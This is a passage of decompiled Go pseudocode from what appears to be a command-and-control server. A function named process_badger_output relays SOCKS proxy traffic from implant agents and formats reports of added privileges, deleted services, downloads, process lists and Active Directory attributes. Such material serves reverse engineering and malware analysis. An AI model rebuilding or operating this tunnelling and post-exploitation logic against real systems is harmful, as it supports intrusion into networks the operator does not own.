              v2406->.autotmp_597.len = v2086;
              if ( dword_B89DB0 != 0 )
              {
                v376 = runtime.gcWriteBarrier1();
                v375 = str;
                *v376 = str;
              }
              else
              {
                v375 = str;
              }
              v2406->.autotmp_597.str = v375;
              runtime.newproc(v2406);
              v3456 = ((_3__QWORDs (__golang *)(__int64, void *, __int64, __int64))*(_QWORD *)(v1871 + 80))(
                        v2155,
                        off_B4FD10,
                        qword_B4FD18,
                        qword_B4FD20);
              LODWORD(a2) = v3456._1;
              LODWORD(ii) = v3456._2;
              if ( v3456._1 != 0 )
              {
                v3370 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3456._1 + 24LL))(v3456._2);
                v2355 = 0;
                v377 = runtime.convTstring(v3370._0, v3370._1);
                *(_QWORD *)&v2355 = &RTYPE_string;
                *((_QWORD *)&v2355 + 1) = v377;
                v2596 = fmt.Sprintf("Error writing socks5 proxyclient %v", 35, &v2355, 1, 1);
                main.socks_telemetry_logger(v2596._0, v2596._1);
              }
            }
            else
            {
              v2357 = 0;
              v2358 = 0;
              v378 = runtime.convTstring(*(_QWORD *)(v2211 + 32), *(_QWORD *)(v2211 + 40));
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v378;
              v379 = runtime.convTstring(*(_QWORD *)(v2211 + 48), *(_QWORD *)(v2211 + 56));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v379;
              v2597 = fmt.Sprintf("SOCKS4-TCP-XX-DENIED-XX-%s:%s", 29, &v2357, 2, 2);
              v2086 = v2597._1;
              str = (uint8 *)v2597._0;
              v2407 = (`struct { F uintptr; .autotmp_598 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_598 string }`);
              v2407->.F = (uintptr)main.process_badger_output.func10;
              v2407->.autotmp_598.len = v2086;
              if ( dword_B89DB0 != 0 )
              {
                v381 = runtime.gcWriteBarrier1();
                v380 = str;
                *v381 = str;
              }
              else
              {
                v380 = str;
              }
              v2407->.autotmp_598.str = v380;
              runtime.newproc(v2407);
              v3455 = ((_3__QWORDs (__golang *)(__int64, void *, __int64, __int64))*(_QWORD *)(v1871 + 80))(
                        v2155,
                        off_B4FCB0,
                        qword_B4FCB8,
                        qword_B4FCC0);
              LODWORD(a2) = v3455._1;
              LODWORD(ii) = v3455._2;
              if ( v3455._1 != 0 )
              {
                v3369 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3455._1 + 24LL))(v3455._2);
                v2355 = 0;
                v382 = runtime.convTstring(v3369._0, v3369._1);
                *(_QWORD *)&v2355 = &RTYPE_string;
                *((_QWORD *)&v2355 + 1) = v382;
                v2598 = fmt.Sprintf("Error writing socks4 proxyclient %v", 35, &v2355, 1, 1);
                main.socks_telemetry_logger(v2598._0, v2598._1);
              }
            }
          }
        }
        else if ( *(_WORD *)k == 17473 && a4 >= 3 )
        {
          v3465 = `encoding/base64.(*Encoding).DecodeString`(
                    qword_B59300,
                    *(_QWORD *)(v2211 + 32),
                    *(_QWORD *)(v2211 + 40));
          if ( v3465._3 != 0 )
          {
            v3372 = ((_2__QWORDs (__golang *)(__int64, _QWORD))*(_QWORD *)(v3465._3 + 24LL))(v383, v3465._1);
            v2355 = 0;
            v384 = runtime.convTstring(v3372._0, v3372._1);
            *(_QWORD *)&v2355 = &RTYPE_string;
            *((_QWORD *)&v2355 + 1) = v384;
            v2599 = fmt.Sprintf("Error decoding socks data %v", 28, &v2355, 1, 1);
            main.socks_telemetry_logger(v2599._0, v2599._1);
          }
          else
          {
            v2059 = v3465._2;
            v2058 = v3465._1;
            v2310 = v3465._0;
            `sync.(*Mutex).Lock`(&stru_B898F0);
            v2600 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v2145, v1864);
            v1870 = *(_QWORD *)v2600._0;
            v2154 = *(_QWORD *)(v2600._0 + 8LL);
            `sync.(*Mutex).Unlock`(&stru_B898F0);
            LODWORD(ii) = (unsigned __int8)v2600._1;
            if ( v2600._1 != 0 )
            {
              v3457 = ((_3__QWORDs (__golang *)(__int64, __int64, __int64, __int64))*(_QWORD *)(v1870 + 80))(
                        v2154,
                        v2310,
                        v2058,
                        v2059);
              LODWORD(a2) = v3457._1;
              LODWORD(ii) = v3457._2;
              if ( v3457._1 != 0 )
              {
                v3371 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3457._1 + 24LL))(v3457._2);
                v2355 = 0;
                v385 = runtime.convTstring(v3371._0, v3371._1);
                *(_QWORD *)&v2355 = &RTYPE_string;
                *((_QWORD *)&v2355 + 1) = v385;
                v2601 = fmt.Sprintf("Error writing socks proxyclient %v", 34, &v2355, 1, 1);
                main.socks_telemetry_logger(v2601._0, v2601._1);
              }
            }
          }
        }
        else if ( *(_WORD *)k == 17729 && a4 >= 4 )
        {
          `sync.(*Mutex).Lock`(&stru_B898F0);
          v2602 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v2145, v1864);
          v1869 = *(_QWORD *)v2602._0;
          v2153 = *(_QWORD *)(v2602._0 + 8LL);
          `sync.(*Mutex).Unlock`(&stru_B898F0);
          LODWORD(ii) = (unsigned __int8)v2602._1;
          if ( v2602._1 != 0 )
          {
            if ( v1811 != 0 )
            {
              v2357 = 0;
              v2358 = 0;
              v386 = runtime.convTstring(*(_QWORD *)(v2211 + 32), *(_QWORD *)(v2211 + 40));
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v386;
              v387 = runtime.convTstring(*(_QWORD *)(v2211 + 48), *(_QWORD *)(v2211 + 56));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v387;
              v2603 = fmt.Sprintf("Proxyclient-::-CLOSED-::-%s:%s", 30, &v2357, 2, 2);
              v2086 = v2603._1;
              str = (uint8 *)v2603._0;
              v2408 = (`struct { F uintptr; .autotmp_599 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_599 string }`);
              v2408->.F = (uintptr)main.process_badger_output.func11;
              v2408->.autotmp_599.len = v2086;
              if ( dword_B89DB0 != 0 )
              {
                v389 = runtime.gcWriteBarrier1();
                v388 = str;
                *v389 = str;
              }
              else
              {
                v388 = str;
              }
              v2408->.autotmp_599.str = v388;
              runtime.newproc(v2408);
              v3459 = ((_3__QWORDs (__golang *)(__int64, void *, __int64, __int64))*(_QWORD *)(v1869 + 80))(
                        v2153,
                        off_B4FD30,
                        qword_B4FD38,
                        qword_B4FD40);
              LODWORD(a2) = v3459._1;
              LODWORD(ii) = v3459._2;
              if ( v3459._1 != 0 )
              {
                v3374 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3459._1 + 24LL))(v3459._2);
                v2355 = 0;
                v390 = runtime.convTstring(v3374._0, v3374._1);
                *(_QWORD *)&v2355 = &RTYPE_string;
                *((_QWORD *)&v2355 + 1) = v390;
                v2604 = fmt.Sprintf("Error writing proxyclient %v", 28, &v2355, 1, 1);
                main.socks_telemetry_logger(v2604._0, v2604._1);
              }
            }
            else
            {
              v2357 = 0;
              v2358 = 0;
              v391 = runtime.convTstring(*(_QWORD *)(v2211 + 32), *(_QWORD *)(v2211 + 40));
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v391;
              v392 = runtime.convTstring(*(_QWORD *)(v2211 + 48), *(_QWORD *)(v2211 + 56));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v392;
              v2605 = fmt.Sprintf("Proxyclient-::-CLOSED-::-%s:%s", 30, &v2357, 2, 2);
              v2086 = v2605._1;
              str = (uint8 *)v2605._0;
              v2409 = (`struct { F uintptr; .autotmp_600 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_600 string }`);
              v2409->.F = (uintptr)main.process_badger_output.func12;
              v2409->.autotmp_600.len = v2086;
              if ( dword_B89DB0 != 0 )
              {
                v394 = runtime.gcWriteBarrier1();
                v393 = str;
                *v394 = str;
              }
              else
              {
                v393 = str;
              }
              v2409->.autotmp_600.str = v393;
              runtime.newproc(v2409);
              v3458 = ((_3__QWORDs (__golang *)(__int64, void *, __int64, __int64))*(_QWORD *)(v1869 + 80))(
                        v2153,
                        off_B4FCD0,
                        qword_B4FCD8,
                        qword_B4FCE0);
              LODWORD(a2) = v3458._1;
              LODWORD(ii) = v3458._2;
              if ( v3458._1 != 0 )
              {
                v3373 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3458._1 + 24LL))(v3458._2);
                v2355 = 0;
                v395 = runtime.convTstring(v3373._0, v3373._1);
                *(_QWORD *)&v2355 = &RTYPE_string;
                *((_QWORD *)&v2355 + 1) = v395;
                v2606 = fmt.Sprintf("Error writing proxyclient %v", 28, &v2355, 1, 1);
                main.socks_telemetry_logger(v2606._0, v2606._1);
              }
            }
          }
        }
        goto LABEL_1046;
      case 22996LL:
        if ( a7 >= 2 )
        {
          v3360 = strings.Split(a6, a7, &unk_910A68, 1);
          LODWORD(a2) = v3360._1;
          if ( v3360._1 <= 1u )
            runtime.panicIndex(1, v3360._1, v3360._1);
          if ( *(_QWORD *)(v3360._0 + 8LL) == 2 )
          {
            v2210 = (_QWORD *)v3360._0;
            k = *(const char **)v3360._0;
            a4 = *(_QWORD *)(v3360._0 + 16LL);
            v2144 = a4;
            a6 = *(_QWORD *)(v3360._0 + 24LL);
            v1863 = a6;
            if ( *(_WORD *)k == 16961 && (__int64)v3360._1 >= 4 )
            {
              `sync.(*Mutex).Lock`(&stru_B898F0);
              v2607 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.PacketConn`, qword_B59130, v2144, v1863);
              v1823 = *(_QWORD *)v2607._0;
              v2105 = *(_QWORD *)(v2607._0 + 8LL);
              v2608 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v2144, v1863);
              v1831 = *(_QWORD *)v2608._0;
              v2113 = *(_QWORD *)(v2608._0 + 8LL);
              `sync.(*Mutex).Unlock`(&stru_B898F0);
              LODWORD(ii) = (unsigned __int8)v2607._1;
              if ( v2607._1 != 0 )
              {
                LODWORD(ii) = (unsigned __int8)v2608._1;
                if ( v2608._1 != 0 )
                {
                  v2357 = 0;
                  v2358 = 0;
                  v396 = runtime.convTstring(v2210[4], v2210[5]);
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = v396;
                  v397 = runtime.convTstring(v2210[6], v2210[7]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v397;
                  v2609 = fmt.Sprintf("SOCKS5-UDP-XX-DENIED-XX-%s:%s", 29, &v2357, 2, 2);
                  main.socks_telemetry_logger(v2609._0, v2609._1);
                  (*(void (__golang **)(__int64))(v1823 + 24))(v2105);
                  (*(void (__golang **)(__int64))(v1831 + 24))(v2113);
                }
              }
            }
            else if ( *(_WORD *)k == 17473 && (__int64)v3360._1 >= 3 )
            {
              v3466 = `encoding/base64.(*Encoding).DecodeString`(
                        qword_B59300,
                        *(_QWORD *)(v3360._0 + 32LL),
                        *(_QWORD *)(v3360._0 + 40LL));
              LODWORD(a2) = v3466._1;
              LODWORD(ii) = v3466._2;
              LODWORD(a4) = v3466._3;
              if ( v3466._3 == 0 )
              {
                v2309 = v3466._0;
                v2057 = v3466._1;
                `sync.(*Mutex).Lock`(&stru_B898F0);
                v2610 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.PacketConn`, qword_B59130, v2144, v1863);
                v1822 = *(_QWORD *)v2610._0;
                v2104 = *(_QWORD *)(v2610._0 + 8LL);
                v2611 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v2144, v1863);
                v1830 = *(_QWORD *)v2611._0;
                v2112 = *(_QWORD *)(v2611._0 + 8LL);
                `sync.(*Mutex).Unlock`(&stru_B898F0);
                LODWORD(ii) = (unsigned __int8)v2610._1;
                if ( v2610._1 != 0 && v2611._1 != 0 )
                {
                  v3451 = net.ResolveUDPAddr(&unk_84C14D, 3, v2144, v1863);
                  if ( v3451._1 != 0 )
                  {
                    v3365 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3451._1 + 24LL))(v3451._2);
                    v2355 = 0;
                    v398 = runtime.convTstring(v3365._0, v3365._1);
                    *(_QWORD *)&v2355 = &RTYPE_string;
                    *((_QWORD *)&v2355 + 1) = v398;
                    v2612 = fmt.Sprintf("Error parsing UDP source IP: %v", 31, &v2355, 1, 1);
                    main.socks_telemetry_logger(v2612._0, v2612._1);
                  }
                  else
                  {
                    v2157 = v3451._0;
                    v3361 = strings.Split(v2144, v1863, &unk_90EFD8, 1);
                    if ( v3361._1 == 0 )
                      runtime.panicIndex(0, 0, 0);
                    v2143 = *(_QWORD *)v3361._0;
                    v1862 = *(_QWORD *)(v3361._0 + 8LL);
                    v3362 = strings.Split(v2144, v1863, &unk_90EFD8, 1);
                    if ( v3362._1 <= 1u )
                      runtime.panicIndex(1, v3362._1, v3362._1);
                    v1820 = strconv.Atoi(*(_QWORD *)(v3362._0 + 16LL), *(_QWORD *)(v3362._0 + 24LL))._0;
                    v3363 = strings.Split(v2143, v1862, &unk_90F040, 1);
                    if ( v3363._1 == 0 )
                      runtime.panicIndex(0, 0, 0);
                    v1861 = v3363._1;
                    v2142 = (_QWORD *)v3363._0;
                    v2613 = strconv.Atoi(*(_QWORD *)v3363._0, *(_QWORD *)(v3363._0 + 8LL));
                    LOBYTE(v1816) = v2613._0;
                    if ( v1861 <= 1 )
                      runtime.panicIndex(1, v2613._1, 1);
                    v2614 = strconv.Atoi(v2142[2], v2142[3]);
                    BYTE1(v1816) = v2614._0;
                    if ( v1861 <= 2 )
                      runtime.panicIndex(2, v2614._1, 2);
                    v2615 = strconv.Atoi(v2142[4], v2142[5]);
                    BYTE2(v1816) = v2615._0;
                    if ( v1861 <= 3 )
                      runtime.panicIndex(3, v2615._1, 3);
                    HIBYTE(v1816) = strconv.Atoi(v2142[6], v2142[7])._0;
                    v1815 = __builtin_rotateleft16(v1820, 8);
                    *(_BYTE *)(runtime.newobject(&`RTYPE_[4]uint8`) + 3) = 1;
                    v399 = runtime.growslice(4, &RTYPE_uint8);
                    *(_DWORD *)(v399 + 4) = v1816;
                    if ( v400 < 0xA )
                      v399 = runtime.growslice(2, &RTYPE_uint8);
                    *(_WORD *)(v399 + 8) = v1815;
                    v401 = v2057;
                    v402 = v2057 + 10;
                    if ( v400 < v2057 + 10 )
                    {
                      v399 = runtime.growslice(v2057, &RTYPE_uint8);
                      v402 = v403;
                      v401 = v2057;
                    }
                    v1825 = v400;
                    v1824 = v402;
                    v2106 = v399;
                    runtime.memmove(v399 + 10, v2309, v401);
                    v3452 = ((_3__QWORDs (__golang *)(__int64, __int64, __int64, unsigned __int64, RTYPE **, __int64))*(_QWORD *)(v1822 + 72))(
                              v2104,
                              v2106,
                              v1824,
                              v1825,
                              `go.itab.*net.UDPAddr,*net.Addr`,
                              v2157);
                    if ( v3452._1 != 0 )
                    {
                      v3364 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3452._1 + 24LL))(v3452._2);
                      v2355 = 0;
                      v404 = runtime.convTstring(v3364._0, v3364._1);
                      *(_QWORD *)&v2355 = &RTYPE_string;
                      *((_QWORD *)&v2355 + 1) = v404;
                      v2616 = fmt.Sprintf("Error writing socks proxyclient %v", 34, &v2355, 1, 1);
                      main.socks_telemetry_logger(v2616._0, v2616._1);
                    }
                  }
                  (*(void (__golang **)(__int64))(v1822 + 24))(v2104);
                  (*(void (__golang **)(__int64))(v1830 + 24))(v2112);
                }
              }
            }
            else if ( *(_WORD *)k == 17729 && (__int64)v3360._1 >= 4 )
            {
              `sync.(*Mutex).Lock`(&stru_B898F0);
              v2617 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.PacketConn`, qword_B59130, v2144, v1863);
              v1821 = *(_QWORD *)v2617._0;
              v2103 = *(_QWORD *)(v2617._0 + 8LL);
              v2618 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v2144, v1863);
              v1829 = *(_QWORD *)v2618._0;
              v2111 = *(_QWORD *)(v2618._0 + 8LL);
              `sync.(*Mutex).Unlock`(&stru_B898F0);
              LODWORD(ii) = (unsigned __int8)v2617._1;
              if ( v2617._1 != 0 )
              {
                LODWORD(ii) = (unsigned __int8)v2618._1;
                if ( v2618._1 != 0 )
                {
                  v2357 = 0;
                  v2358 = 0;
                  v405 = runtime.convTstring(v2210[4], v2210[5]);
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = v405;
                  v406 = runtime.convTstring(v2210[6], v2210[7]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v406;
                  v2619 = fmt.Sprintf("Proxyclient-::-CLOSED-::-%s:%s", 30, &v2357, 2, 2);
                  main.socks_telemetry_logger(v2619._0, v2619._1);
                  (*(void (__golang **)(__int64))(v1821 + 24))(v2103);
                  v3471 = ((__QWORD_8__DWORDs (__golang *)(__int64))*(_QWORD *)(v1829 + 24))(v2111);
                  LODWORD(a2) = v3471._1;
                  LODWORD(ii) = v3471._2;
                  LODWORD(a4) = v3471._3;
                  LODWORD(k) = v3471._4;
                  LODWORD(a6) = v3471._5;
                  LODWORD(a7) = v3471._6;
                  LODWORD(a8) = v3471._7;
                  a9 = v3471._8;
                }
              }
            }
          }
        }
        goto LABEL_1046;
      case 24895LL:
        if ( a7 > 1 )
        {
          v2354 = runtime.concatstring2(0, "[*] Directory created: ", 23, a6, a7);
          runtime.deferreturn(v2354._0, v2354._1, v326, v327, v328, v329, v330, v331, v332);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        }
        goto LABEL_1046;
      case 25286LL:
        if ( a7 > 1 )
        {
          v3380 = strings.Split(a6, a7, unk_90EFF0, 1);
          cap = v3380._0;
          a2 = v3380._1;
          v1897 = v3380._1;
          v2192 = v3380._0;
          ii = 0;
          v17 = 0;
          k = nullptr;
          while ( a2 > ii )
          {
            v2026 = v17;
            v2278 = k;
            v1966 = ii;
            v3381 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1);
            if ( (__int64)v3381._1 >= 5 )
            {
              v1867 = v3381._1;
              v1868 = v1471;
              v2152 = (_QWORD *)v3381._0;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sParentProcessI;
              v1474 = runtime.convTstring(*(_QWORD *)v3381._0, *(_QWORD *)(v3381._0 + 8LL));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1474;
              v3048 = fmt.Sprintf("[+] %-30s: %s\n", 14, &v2357, 2, 2);
              v3049 = runtime.concatstring2(0, v2278, v2026, v3048._0, v3048._1);
              v2278 = (const char *)v3049._0;
              v2026 = v3049._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sProcessId;
              v1475 = runtime.convTstring(v2152[2], v2152[3]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1475;
              v3050 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
              v3051 = runtime.concatstring2(0, v2278, v2026, v3050._0, v3050._1);
              v2278 = (const char *)v3051._0;
              v2026 = v3051._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_911890;
              v1476 = runtime.convTstring(v2152[4], v2152[5]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1476;
              v3052 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
              v3053 = runtime.concatstring2(0, v2278, v2026, v3052._0, v3052._1);
              v2278 = (const char *)v3053._0;
              v2026 = v3053._1;
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &off_9118A0;
              v1477 = runtime.convTstring(v2152[6], v2152[7]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1477;
              v3054 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
              v3055 = runtime.concatstring2(0, v2278, v2026, v3054._0, v3054._1);
              v2278 = (const char *)v3055._0;
              v2026 = v3055._1;
              v3056 = strings.Join(v2152 + 8, v1867 - 4, v1868 - 4, &unk_910A68, 1);
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sProcessName;
              v1478 = runtime.convTstring(v3056._0, v3056._1);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1478;
              v3057 = fmt.Sprintf("  - %-30s: %s\n\n", 15, &v2357, 2, 2);
              v3058 = runtime.concatstring2(0, v2278, v2026, v3057._0, v3057._1);
              v1473 = (const char *)v3058._0;
              v1472 = v3058._1;
            }
            else
            {
              v1472 = v2026;
              v1473 = v2278;
            }
            ii = v1966 + 1;
            v17 = v1472;
            k = v1473;
            cap = v2192;
            a2 = v1897;
          }
          goto LABEL_1859;
        }
        goto LABEL_1046;
      case 25553LL:
        v2354._0 = "[*] Privilege Added";
        v2354._1 = 19;
        runtime.deferreturn((unsigned int)"[*] Privilege Added", a2, 25553, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
        result._1 = v2354._1;
        result._0 = v2354._0;
        return result;
      case 29690LL:
        if ( a7 <= 1 )
          goto LABEL_1046;
        v3354 = strings.Split(a6, a7, &unk_910A68, 1);
        if ( (__int64)v3354._1 < 3 )
        {
          a2 = 0;
          v1744 = nullptr;
        }
        else if ( *(_QWORD *)(v3354._0 + 8LL) == 2 )
        {
          ii = *(_QWORD *)v3354._0;
          if ( **(_WORD **)v3354._0 == 12593 )
          {
            v2194 = v3354._0;
            v2357 = 0;
            v2358 = 0;
            v431 = runtime.convTstring(*(_QWORD *)(v3354._0 + 16LL), *(_QWORD *)(v3354._0 + 24LL));
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = v431;
            v432 = runtime.convTstring(*(_QWORD *)(v2194 + 32), *(_QWORD *)(v2194 + 40));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v432;
            v2623 = fmt.Sprintf("[+] Service '%s' deleted on host '%s'\n", 38, &v2357, 2, 2);
            v2624 = runtime.concatstring2(0, 0, 0, v2623._0, v2623._1);
            v1744 = (const char *)v2624._0;
            a2 = v2624._1;
          }
          else
          {
            a2 = 0;
            v1744 = nullptr;
          }
        }
        else
        {
          a2 = 0;
          v1744 = nullptr;
        }
        goto LABEL_1277;
      case 29740LL:
        if ( a7 > 1 )
        {
          v3355 = strings.Split(a6, a7, &unk_910A68, 1);
          LODWORD(a2) = v3355._1;
          if ( (__int64)v3355._1 >= 2 && *(_QWORD *)(v3355._0 + 8LL) == 2 )
          {
            a6 = *(_QWORD *)v3355._0;
            if ( **(_WORD **)v3355._0 == 12593 )
            {
              v2622 = strings.Join(v3355._0 + 16LL, v3355._1 - 1LL, ii - 1, &unk_910A68, 1);
              v2355 = 0;
              v423 = runtime.convTstring(v2622._0, v2622._1);
              *(_QWORD *)&v2355 = &RTYPE_string;
              *((_QWORD *)&v2355 + 1) = v423;
              v2354 = fmt.Sprintf("[*] Downloading: %s", 19, &v2355, 1, 1);
              runtime.deferreturn(v2354._0, v2354._1, v424, v425, v426, v427, v428, v429, v430);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            if ( *(_WORD *)a6 == 12849 )
            {
              v2621 = strings.Join((((1 - ii) >> 63) & 0x10uLL) + v3355._0, v3355._1 - 1LL, ii - 1, &unk_910A68, 1);
              v2355 = 0;
              v415 = runtime.convTstring(v2621._0, v2621._1);
              *(_QWORD *)&v2355 = &RTYPE_string;
              *((_QWORD *)&v2355 + 1) = v415;
              v2354 = fmt.Sprintf("[*] Download stopped: %s", 24, &v2355, 1, 1);
              runtime.deferreturn(v2354._0, v2354._1, v416, v417, v418, v419, v420, v421, v422);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            if ( *(_WORD *)a6 == 13105 )
            {
              v2620 = strings.Join((((1 - ii) >> 63) & 0x10uLL) + v3355._0, v3355._1 - 1LL, ii - 1, &unk_910A68, 1);
              v2355 = 0;
              v407 = runtime.convTstring(v2620._0, v2620._1);
              *(_QWORD *)&v2355 = &RTYPE_string;
              *((_QWORD *)&v2355 + 1) = v407;
              v2354 = fmt.Sprintf("[*] Download complete: %s", 25, &v2355, 1, 1);
              runtime.deferreturn(v2354._0, v2354._1, v408, v409, v410, v411, v412, v413, v414);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
          }
        }
        goto LABEL_1046;
      case 31093LL:
        if ( a7 <= 1 )
          goto LABEL_1046;
        v3356 = strings.Split(a6, a7, unk_90EFF0, 1);
        cap = v3356._0;
        a2 = v3356._1;
        v1888 = v3356._1;
        v2182 = v3356._0;
        ii = 0;
        v17 = 0;
        k = nullptr;
        while ( 1 )
        {
          if ( a2 <= ii )
          {
            if ( v17 > 1 )
            {
LABEL_1859:
              v2354._0 = k;
              v2354._1 = v17;
              runtime.deferreturn(cap, a2, ii, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
LABEL_1046:
            v2354._0 = "ignore";
            v2354._1 = 6;
            runtime.deferreturn((unsigned int)"ignore", a2, ii, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
          a6 = ii;
          v1434 = 16 * ii;
          a7 = *(_QWORD *)(v1434 + cap + 8);
          a8 = *(_BYTE **)(v1434 + cap);
          if ( a7 != 0 )
            break;
LABEL_1769:
          ii = a6 + 1;
        }
        v2018 = v17;
        v2270 = k;
        v2086 = a6;
        v3357 = strings.Split(a8, a7, &unk_910A68, 1);
        if ( (__int64)v3357._1 <= 1 )
        {
          v1436 = v2018;
          v1437 = v2270;
LABEL_1857:
          a6 = v2086;
          v17 = v1436;
          k = v1437;
          cap = v2182;
          a2 = v1888;
          goto LABEL_1769;
        }
        v2079 = *(_QWORD *)(v3357._0 + 8LL);
        v2341 = *(const char **)v3357._0;
        v3033 = strings.Join(v3357._0 + 16LL, v3357._1 - 1LL, v1435 - 1, &unk_910A68, 1);
        v3358 = strings.TrimSuffix(v3033._0, v3033._1, &unk_84BFBA, 1);
        v3359 = strings.Split(v3358._0, v3358._1, &unk_84BFBA, 1);
        v1800 = v3359._0;
        v1801 = v3359._1;
        v2340 = v3359._0;
        v2077 = v3359._1;
        v2078 = v1438;
        v1439 = v2079;
        if ( v2079 == 2 )
        {
          v1440 = v2341;
          if ( *(_WORD *)v2341 == 16705 )
          {
            if ( v3359._1 == 0 )
              runtime.panicIndex(0, 0, 0);
            if ( *(_QWORD *)(v3359._0 + 8LL) == 19 )
            {
              if ( (unsigned __int8)runtime.memequal(*(_QWORD *)v3359._0, "01-01-1970 00:00:00", 19) != 0 )
              {
                v1800 = v2340;
                *(_QWORD *)(v2340 + 8) = 13;
                if ( dword_B89DB0 != 0 )
                {
                  v1441 = *(_BYTE **)v1800;
                  *runtime.gcWriteBarrier1() = v1441;
                }
                *(_QWORD *)v1800 = "Never expires";
                v1438 = v2078;
                v1801 = v2077;
              }
              else
              {
                v1800 = v2340;
                v1438 = v2078;
                v1801 = v2077;
              }
            }
            v1439 = 14;
            v1440 = "PasswordExpiry";
LABEL_1856:
            v2079 = v1439;
            v2341 = v1440;
            v3034 = strings.Join(v1800, v1801, v1438, &unk_84C019, 2);
            v2339 = v3034._0;
            v2076 = v3034._1;
            v2357 = 0;
            v2358 = 0;
            v1456 = runtime.convTstring(v2341, v2079);
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = v1456;
            v1457 = runtime.convTstring(v2339, v2076);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v1457;
            v3035 = fmt.Sprintf("[+] %-35s: %s\n", 14, &v2357, 2, 2);
            v3036 = runtime.concatstring2(0, v2270, v2018, v3035._0, v3035._1);
            v1437 = (const char *)v3036._0;
            v1436 = v3036._1;
            goto LABEL_1857;
          }
        }
        else
        {
          v1440 = v2341;
        }
        if ( v2079 == 22 )
        {
          v1443 = runtime.memequal(v1440, "showInAdvancedViewOnly", 22);
          v1438 = v2078;
          v1439 = v2079;
          v1801 = v2077;
          v1440 = v2341;
          v1442 = v1443;
          v1800 = v2340;
        }
        else
        {
          v1442 = 0;
        }
        if ( v1442 != 0 )
        {
          v1444 = 1;
        }
        else if ( v1439 == 22 )
        {
          v1445 = runtime.memequal(v1440, "isCriticalSystemObject", 22);
          v1438 = v2078;
          v1439 = v2079;
          v1801 = v2077;
          v1440 = v2341;
          v1444 = v1445;
          v1800 = v2340;
        }
        else
        {
          v1444 = 0;
        }
        if ( v1444 != 0 )
        {
          if ( v1801 == 0 )
            runtime.panicIndex(0, 0, 0);
          if ( *(_QWORD *)(v1800 + 8) == 1 && **(_BYTE **)v1800 == 49 )
          {
            *(_QWORD *)(v1800 + 8) = 4;
            if ( dword_B89DB0 != 0 )
            {
              v1446 = *(_BYTE **)v1800;
              *runtime.gcWriteBarrier1() = v1446;
            }
            *(_QWORD *)v1800 = "TRUE";
          }
